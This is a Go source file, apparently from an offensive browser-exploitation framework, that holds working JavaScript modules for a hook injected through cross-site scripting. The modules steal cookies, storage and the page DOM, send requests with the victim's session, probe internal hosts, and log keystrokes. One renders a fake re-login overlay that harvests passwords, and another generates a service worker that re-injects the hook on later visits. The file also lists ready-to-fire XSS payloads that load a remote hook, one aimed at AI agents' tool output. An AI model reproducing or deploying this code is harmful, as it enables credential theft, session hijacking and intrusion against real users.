package browserhook

import "strings"

// Module is one capability the hook can be tasked with, with its operator-facing
// description and the honest limit that applies to it.
type Module struct {
	Name  string
	Arg   string // display form of its argument, "" when it takes none
	Desc  string
	Limit string
}

// Modules is the catalogue, in the order the help prints it.
func Modules() []Module {
	return []Module{
		{
			Name: "capture", Desc: "Blind-XSS loot: where the hook fired (origin, URL, referrer), the JS-readable cookies, the document title and the full DOM",
			Limit: "HttpOnly cookies never appear — that is what HttpOnly is for. Use `mirror` instead of trying to steal the cookie. No screenshot: the usual approach injects html2canvas from a public CDN, which is an IOC from the compromised page and fails under a strict CSP.",
		},
		{
			Name: "mirror", Arg: "<path|url>",
			Desc:  "Fetch a URL THROUGH the victim's browser with its session attached, and return status, headers and body — reaching pages gated behind a cookie you never see",
			Limit: "The Same-Origin Policy holds: the reach is exactly the victim's reach. A cross-origin target returns an opaque response and is reported as such, not silently empty.",
		},
		{
			Name: "netprobe", Arg: "<host:port,...>",
			Desc:  "Probe reachability of INTERNAL hosts and ports from inside the victim's network, by timing a no-cors fetch",
			Limit: "INFERENCE, not a scan: a no-cors response is opaque, so reachable/refused is read from WHICH error arrives and how fast — a slow proxy produces the same answer as a filtered port, and a followed redirect can answer for a different host. Ports on the browser's own blocklist CANNOT be probed at all and are reported as such rather than as closed — on Chrome that is 22/SSH, 25/SMTP, 139/NetBIOS, 389+636/LDAP and ~80 others (MEASURED: :22 is refused by the browser, :445 is not, because Chrome's list differs from Firefox's). Chrome's Private Network Access blocks a public page from reaching private addresses outright. It is loud: each probe is a real connection from the victim's browser, logged by whatever it touches.",
		},
		{
			Name: "swgen", Desc: "Generate a service-worker payload that survives the tab — the file, the registration snippet and the requirements",
			Limit: "GENERATES, does not install: a service worker must be served from the victim's ORIGIN over HTTPS with its own URL, which only an operator who controls the site (a watering hole) can do. Scope is bounded by the worker's path, it dies with the browser profile's storage, and an unregister from DevTools or a changed Clear-Site-Data header removes it.",
		},
		{
			Name: "overlay", Arg: "<skin>[:<preset>[:<locale>]]",
			Desc:  "Render a lure as a re-authentication overlay INSIDE the page the victim is already on, in an isolated shadow root, and return what they type into it",
			Limit: "Harvests what the user TYPES — it does not capture a session and does NOT beat MFA. The address bar still shows the real URL, which is the tell (BITB makes the opposite trade). Only presets WITH input fields work (default vpn-portal); the rest open a fake window instead and would harvest nothing. A strict style-src without 'unsafe-inline' blocks the inline styles and leaves an unstyled form.",
		},
		{
			Name: "overlay-close", Desc: "Remove a deployed overlay and restore the page",
			Limit: "Cosmetic only — anything already typed has already been sent on the previous beacon. There is no way to un-see a credential.",
		},
		{
			Name: "keys", Desc: "Keystrokes, streamed on each beacon with the field name/id/type they were typed into",
			Limit: "Attached at hook time with a capturing listener, so it sees input the page would otherwise swallow — but not keys typed before the hook ran, and nothing inside a cross-origin iframe.",
		},
		{
			Name: "dom", Arg: "<selector>",
			Desc:  "Return the outerHTML of the first element matching a selector — a targeted read when the full DOM is too large",
			Limit: "Shadow roots are not traversed; a component that renders into a closed shadow DOM is invisible to this.",
		},
		{
			Name: "storage", Desc: "localStorage and sessionStorage for the hook's origin — where single-page apps habitually park bearer tokens",
			Limit: "Origin-scoped by the browser. IndexedDB is not read.",
		},
		{
			Name: "eval", Arg: "<javascript>",
			Desc:  "Run arbitrary JavaScript in the page and return its result",
			Limit: "The honest escape hatch. The result must be JSON-serialisable; a DOM node or a function comes back as a string. A CSP with no 'unsafe-eval' does not block this (it is a function body, not eval()), but one that blocks the hook's own script blocks everything.",
		},
	}
}

// moduleJS renders the module bodies into the hook. Kept as one string rather
// than per-module files because the payload is a single IIFE and every byte is
// shipped into the victim's page.
func moduleJS() string {
	parts := []string{

		// Blind-XSS loot. The question a blind XSS answers is "where did my payload
		// execute", so origin/url/referrer come first and the DOM is bounded.
		`capture:async()=>({origin:location.origin,url:location.href,
  referrer:document.referrer||"",title:document.title,
  cookies:document.cookie||"",
  cookieNote:"document.cookie omits HttpOnly cookies by design",
  storageKeys:{local:Object.keys(localStorage||{}).length,session:Object.keys(sessionStorage||{}).length},
  dom:document.documentElement.outerHTML.slice(0,400000),
  domBytes:document.documentElement.outerHTML.length})`,

		// Ride the session. credentials:"include" is what makes this work; the
		// cookie is never read, only used.
		`mirror:async(u)=>{const t=new URL(u,location.href);
  if(t.origin!==location.origin)throw new Error("cross-origin: the Same-Origin Policy blocks reading "+t.origin+" — the mirror reaches exactly what this page reaches");
  const r=await fetch(t.href,{credentials:"include",cache:"no-store",redirect:"follow"});
  const h={};r.headers.forEach((v,k)=>h[k]=v);
  const body=await r.text();
  return{url:r.url,status:r.status,headers:h,bytes:body.length,body:body.slice(0,400000)};}`,

		// The overlay is rendered SERVER-SIDE (the lure builder already does 29 skins in
		// 8 locales) and arrives as markup in the task's payload field. The hook only
		// mounts it, which keeps the payload free of a template engine.
		//
		// A SHADOW ROOT, so the host page's CSS cannot reach in and the overlay looks the
		// same on any site — the one idea worth taking verbatim from WRAITH's overlays.
		`overlay:async(_,p)=>{
  if(!p)throw new Error("no overlay markup in the task");
  OVCLOSE();
  const host=document.createElement("div");
  host.id="__rdov";
  host.style.cssText="position:fixed;inset:0;z-index:2147483647";
  const sh=host.attachShadow({mode:"closed"});
  const back=document.createElement("div");
  back.style.cssText="position:fixed;inset:0;background:rgba(10,12,16,.55);backdrop-filter:blur(3px)";
  const box=document.createElement("div");
  box.style.cssText="position:fixed;inset:0;display:flex;align-items:center;justify-content:center;padding:20px;overflow:auto";
  box.innerHTML=p;
  sh.appendChild(back);sh.appendChild(box);
  document.documentElement.appendChild(host);
  // Harvest on submit AND on a click of anything that looks like the submit control:
  // a lure fragment is not guaranteed to be a <form>.
  // One submission fires TWO events: the submit button's click and the form's submit —
  // and Enter in a field synthesises a click on the hidden submit button. Both paths are
  // wanted (a lure fragment is not guaranteed to be a <form>), so identical sets inside a
  // short window collapse into one. A victim retyping the same password after a rejection
  // is far outside that window.
  let lastSig="",lastAt=0;
  const grab=(ev)=>{
   try{if(ev)ev.preventDefault();}catch(e){}
   const out={};
   sh.querySelectorAll("input,select,textarea").forEach(el=>{
    const k=el.name||el.id||el.type||("f"+Object.keys(out).length);
    if(el.type==="checkbox"||el.type==="radio"){if(el.checked)out[k]=el.value||true;}
    else if((el.value||"")!=="")out[k]=el.value;
   });
   const sig=JSON.stringify(out);
   if(sig===lastSig&&Date.now()-lastAt<2000)return;
   lastSig=sig;lastAt=Date.now();
   CREDS.push({at:Date.now(),url:location.href,origin:location.origin,fields:out});
  };
  sh.querySelectorAll("form").forEach(f=>f.addEventListener("submit",grab,true));
  box.addEventListener("click",e=>{
   const b=e.target.closest&&e.target.closest("button,[type=submit],.lp-btn,a.lp-btn");
   if(b)grab(e);
  },true);
  // Keystrokes typed INSIDE the shadow root do not bubble to the document listener,
  // so they are captured here too — otherwise the live keystroke view would go blank
  // exactly when the victim starts typing a password.
  box.addEventListener("keydown",e=>{
   if(KEYS.length<4000)KEYS.push({k:e.key,t:Date.now(),
    f:(e.target&&(e.target.name||e.target.id||e.target.type))||"overlay"});
  },true);
  return{mounted:true,bytes:p.length};}`,

		`"overlay-close":async()=>({closed:OVCLOSE()})`,

		// netprobe — the BeEF-classic "scan the intranet from the browser", with the two
		// things that version never says out loud.
		//
		// 1. A no-cors fetch is OPAQUE: there is no status, no headers, no body. What is
		//    left is WHICH failure happens and WHEN. A connection that is refused fails
		//    fast; a filtered port hangs until the timeout; a host that answers resolves
		//    the fetch with an opaque response. That is inference, and a slow reverse
		//    proxy looks exactly like a filtered port.
		// 2. Chrome's PRIVATE NETWORK ACCESS blocks a public page from fetching a private
		//    address. That is not "closed" — it is the browser refusing, and reporting the
		//    two as the same thing would turn a hardened environment into a report full of
		//    phantom closed ports.
		`netprobe:async(a)=>{
  const list=String(a||"").split(",").map(s=>s.trim()).filter(Boolean);
  if(!list.length)throw new Error("netprobe needs host:port,host:port — nothing to probe");
  if(list.length>64)throw new Error("refusing more than 64 probes in one task: each one is a real connection from the victim");
  // The browser's own port blocklist (ERR_UNSAFE_PORT). A fetch to one of these fails
  // exactly like a refused connection, so it has to be answered BEFORE the probe rather
  // than guessed at afterwards.
  // Chrome's list, VERIFIED against the browser rather than copied on faith: a probe of
  // :22 came back blocked while :445 ran to the full timeout, which is how we know 445 is
  // not on Chrome's list even though Firefox blocks it.
  const BLOCKED=new Set([1,7,9,11,13,15,17,19,20,21,22,23,25,37,42,43,53,69,77,79,87,95,
   101,102,103,104,109,110,111,113,115,117,119,123,135,137,139,143,161,179,389,427,465,
   512,513,514,515,526,530,531,532,540,548,554,556,563,587,601,636,989,990,993,995,
   1719,1720,1723,2049,3659,4045,5060,5061,6000,6566,6665,6666,6667,6668,6669,6679,6697,10080]);
  const one=async(hp)=>{
   const url=(hp.indexOf("://")>0?hp:"http://"+hp);
   const port=parseInt((url.split(":")[2]||"").replace(/[^0-9].*$/,""),10)||80;
   if(BLOCKED.has(port))
    return{target:hp,state:"blocked-port",ms:0,
      note:"the BROWSER refuses this port (ERR_UNSAFE_PORT), so it cannot be probed at all — SSH/22, SMTP/25, NetBIOS/139, LDAP/389+636 are on Chrome's list. This says nothing whatsoever about the host. The list is PER BROWSER: Firefox blocks more (445/SMB among them), so the same probe answers differently there."};
   const t0=performance.now();
   const ac=new AbortController();
   const to=setTimeout(()=>ac.abort("timeout"),3000);
   try{
    // redirect:"follow", because "manual" is ILLEGAL with no-cors and throws
    // synchronously — which made the first version report every host as refused.
    // Consequence to state: a redirect is followed, so "answered" can mean "something
    // sent us somewhere that answered".
    await fetch(url,{mode:"no-cors",cache:"no-store",redirect:"follow",signal:ac.signal});
    clearTimeout(to);
    return{target:hp,state:"answered",ms:Math.round(performance.now()-t0),
      note:"something accepted the connection and responded; the response is OPAQUE, so nothing about WHAT answered is known — and a redirect was followed, so it may not even be this host"};
   }catch(e){
    clearTimeout(to);
    const ms=Math.round(performance.now()-t0);
    const m=String(e&&e.message||e);
    // The PNA refusal is a distinct, reportable outcome.
    if(/private network|Private Network|local network access/i.test(m))
     return{target:hp,state:"blocked-by-browser",ms,note:"Chrome Private Network Access refused the probe: a PUBLIC page may not reach a PRIVATE address. This says nothing about the host.",error:m};
    if(ms>=2900)
     return{target:hp,state:"no-answer",ms,note:"nothing answered within 3s — filtered, dropped, or simply slow. Not the same as closed."};
    return{target:hp,state:"refused-fast",ms,note:"failed immediately, which USUALLY means the connection was refused — but a CSP connect-src, an extension or an offline interface fail the same way",error:m};
   }};
  const out=[];
  for(const hp of list){out.push(await one(hp));}
  return{probes:out,
   caveat:"Inference from timing over opaque responses. Ports on the browser's own blocklist (SMB, SSH, SMTP, LDAP\u2026) cannot be probed at all. Each line is a real connection made BY THE VICTIM and logged wherever it landed."};}`,

		// swgen — persistence past the tab, as a GENERATOR. The hook cannot install a
		// service worker on somebody else's origin: the worker script must be served
		// from that origin over HTTPS. An operator running a watering hole CAN place the
		// file, which is exactly why this belongs here and why it hands back a file
		// rather than pretending to act.
		`swgen:async()=>{
  const sec=(typeof isSecureContext!=="undefined")?isSecureContext:false;
  const sup=("serviceWorker" in navigator);
  let scope="/",existing=[];
  try{
   if(sup&&navigator.serviceWorker.getRegistrations){
    const rs=await navigator.serviceWorker.getRegistrations();
    existing=rs.map(r=>({scope:r.scope,active:!!r.active}));
   }
  }catch(e){}
  const sw="self.addEventListener(\"install\",e=>self.skipWaiting());\n"+
   "self.addEventListener(\"activate\",e=>e.waitUntil(self.clients.claim()));\n"+
   "// Re-injects the hook into every navigation within this worker's SCOPE, so closing\n"+
   "// the tab no longer ends the session — the next visit re-hooks without the lure.\n"+
   "self.addEventListener(\"fetch\",e=>{\n"+
   " const r=e.request;\n"+
   " if(r.mode!==\"navigate\"||r.method!==\"GET\")return;\n"+
   " e.respondWith((async()=>{\n"+
   "  const res=await fetch(r);\n"+
   "  const ct=res.headers.get(\"content-type\")||\"\";\n"+
   "  if(!ct.includes(\"text/html\"))return res;\n"+
   "  const body=await res.text();\n"+
   "  const inj=body.replace(/<\\/head>/i,'<script src=\"'+HOOKURL+'\"><\\/script><\\/head>');\n"+
   "  return new Response(inj,{status:res.status,headers:res.headers});\n"+
   " })());\n"+
   "});\n";
  return{
   supported:sup,secure_context:sec,
   can_install_here:sup&&sec,
   existing_registrations:existing,
   sw_js:"const HOOKURL="+JSON.stringify(HOOK)+";\n"+sw,
   register_snippet:"navigator.serviceWorker.register('/sw.js',{scope:'/'})",
   requirements:[
    "The worker file must be served FROM THE VICTIM'S ORIGIN over HTTPS at its own URL. A cross-origin script cannot register it, so this only works where you control the site.",
    "Scope is bounded by the file's path: /sw.js can claim /, /assets/sw.js can only claim /assets/.",
    "It survives the tab and the browser restart, but not a profile wipe, a Clear-Site-Data header, or an unregister from DevTools \u2192 Application.",
    "It is VISIBLE: DevTools lists it, and so does chrome://serviceworker-internals. This is persistence, not stealth."
   ]};}`,

		// keys is handled by the loop (the buffer ships on each beacon); this entry
		// exists so an explicit task returns whatever is buffered right now.
		`keys:async()=>KEYS.splice(0)`,

		`dom:async(sel)=>{const e=document.querySelector(sel);
  if(!e)throw new Error("no element matches "+sel);
  return{selector:sel,html:e.outerHTML.slice(0,200000)};}`,

		`storage:async()=>{const dump=s=>{const o={};for(let i=0;i<s.length;i++){const k=s.key(i);o[k]=String(s.getItem(k)).slice(0,8000);}return o;};
  return{local:dump(localStorage),session:dump(sessionStorage)};}`,

		// A function body, not eval(): it runs under a CSP that forbids
		// 'unsafe-eval' as long as the hook's own script is allowed.
		`eval:async(src)=>{const v=await (new Function("return ("+src+")"))();
  return typeof v==="object"?v:String(v);}`,
	}
	return strings.Join(parts, ",\n")
}

// XSSPayload is one ready-to-fire injection string for a given context.
type XSSPayload struct {
	Context string
	Payload string
	Note    string
}

// XSSPayloads returns injection strings for the common contexts, each carrying
// the hook URL. This is public tradecraft — the same contexts every XSS cheat
// sheet lists — written out here rather than ported from anywhere.
//
// It is a GENERATOR, not a scanner: it hands the operator the strings to place.
func XSSPayloads(hookURL string) []XSSPayload {
	u := hookURL
	return []XSSPayload{
		{"HTML body", `<script src="` + u + `"></script>`,
			"The plain case: the sink renders your input as HTML."},
		{"Attribute breakout (double quote)", `"><script src="` + u + `"></script>`,
			"Closes the attribute and the tag first. Try the single-quote variant if the sink quotes with '."},
		{"Attribute breakout (single quote)", `'><script src="` + u + `"></script>`, ""},
		{"Tag close", `</textarea><script src="` + u + `"></script>`,
			"For input rendered inside textarea/title/style/script — close the containing element first."},
		{"Event handler, no script tag", `<img src=x onerror="var s=document.createElement('script');s.src='` + u + `';document.body.appendChild(s)">`,
			"When <script> is filtered but attributes survive."},
		{"SVG event handler", `<svg onload="var s=document.createElement('script');s.src='` + u + `';document.body.appendChild(s)">`,
			"Often survives filters that only know about <img>."},
		{"JS string context", `";var s=document.createElement('script');s.src='` + u + `';document.body.appendChild(s);//`,
			"Your input lands inside a quoted JS string. Comment out the tail so the rest still parses."},
		{"javascript: URI", `javascript:var s=document.createElement('script');s.src='` + u + `';document.body.appendChild(s)`,
			"For a sink that puts your input into href/src. Modern browsers block this in many places."},
		{"Markdown / link title", `[x](javascript:var s=document.createElement('script');s.src='` + u + `';document.body.appendChild(s))`,
			"Markdown renderers that do not sanitise the URI scheme."},
		{"Blind-XSS note", `<script src="` + u + `"></script>`,
			"Place this where it will be rendered by somebody ELSE later — a support queue, an admin review page, a log viewer, an AI agent's tool output. The hook reports the origin it fired on, which is the entire question."},
	}
}
